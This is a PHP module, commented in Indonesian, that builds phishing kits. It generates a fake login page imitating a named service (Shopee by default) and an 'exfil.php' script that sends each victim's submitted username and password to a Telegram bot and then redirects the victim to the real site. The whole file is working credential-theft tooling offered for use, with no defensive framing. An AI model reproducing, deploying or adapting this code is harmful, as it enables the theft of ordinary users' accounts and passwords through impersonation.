<?php
// phish.php — Phish kit builder. extra1=layanan, extra2=link asli

declare(strict_types=1);

function mod_phish_run(string $target, string $service, string $realLink): array {
    $service  = trim($service) ?: 'shopee';
    $realLink = trim($realLink) ?: 'https://shopee.co.id';
    $token    = cfg_tg_bot_token();
    $chatId   = cfg_tg_chat_id();

    if ($token === '' || str_contains($token, 'ISI_TOKEN')) {
        return [[
            'ok' => false, 'name' => 'phish_kit', 'event' => 'build',
            'code' => 0, 'msg' => 'TG_BOT_TOKEN belum diset — exfil gak bisa jalan',
        ]];
    }
    if ($chatId === '' || str_contains($chatId, 'GANTI')) {
        return [[
            'ok' => false, 'name' => 'phish_kit', 'event' => 'build',
            'code' => 0, 'msg' => 'TG_CHAT_ID belum diset',
        ]];
    }

    $slug    = preg_replace('/[^a-z0-9]+/i', '-', strtolower($service)) ?? 'service';
    $host    = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $kitDir  = "kits/{$slug}-" . substr(md5($target . $service . microtime()), 0, 8);
    $fullDir = __DIR__ . '/../' . $kitDir;
    @mkdir($fullDir, 0755, true);

    $exfilUrl  = "https://api.telegram.org/bot{$token}/sendMessage";
    $chatIdEsc = addslashes($chatId);
    $serviceEsc = htmlspecialchars($service, ENT_QUOTES);
    $realEsc    = htmlspecialchars($realLink, ENT_QUOTES);

    $indexHtml = <<<HTML
<!doctype html>
<html lang="id"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>{$serviceEsc}</title>
<style>body{margin:0;font-family:sans-serif;background:#f5f5f5}.card{max-width:380px;margin:40px auto;background:#fff;border-radius:12px;padding:24px;box-shadow:0 4px 24px rgba(0,0,0,.1)}h1{font-size:20px;margin:0 0 4px}.sub{color:#888;font-size:13px;margin-bottom:20px}input{width:100%;padding:12px;margin-bottom:10px;border:1px solid #ddd;border-radius:8px;box-sizing:border-box;font-size:15px}button{width:100%;padding:12px;background:#ee4d2d;color:#fff;border:none;border-radius:8px;font-size:15px;cursor:pointer}</style>
</head><body>
<div class="card">
  <h1>{$serviceEsc}</h1>
  <div class="sub">Masuk untuk lanjut</div>
  <form action="exfil.php" method="POST">
    <input name="username" placeholder="Email / No HP" required>
    <input name="password" type="password" placeholder="Password" required>
    <button type="submit">Masuk</button>
  </form>
</div>
</body></html>
HTML;

    $exfilPhp = <<<PHP
<?php
\$url = '{$exfilUrl}';
\$msg = "KIT {$serviceEsc}\\nUser: " . (\$_POST['username'] ?? '-') . "\\nPass: " . (\$_POST['password'] ?? '-');
\$ch = curl_init(\$url);
curl_setopt_array(\$ch, [
    CURLOPT_POST => true,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_POSTFIELDS => json_encode(['chat_id' => '{$chatIdEsc}', 'text' => \$msg]),
    CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
    CURLOPT_TIMEOUT => 5,
]);
curl_exec(\$ch); curl_close(\$ch);
header('Location: {$realEsc}');
PHP;

    @file_put_contents($fullDir . '/index.html', $indexHtml);
    @file_put_contents($fullDir . '/exfil.php', $exfilPhp);

    return [[
        'ok'    => is_file($fullDir . '/index.html'),
        'name'  => 'phish_kit',
        'event' => 'build',
        'code'  => 200,
        'msg'   => "http://{$host}/{$kitDir}/index.html",
    ]];
}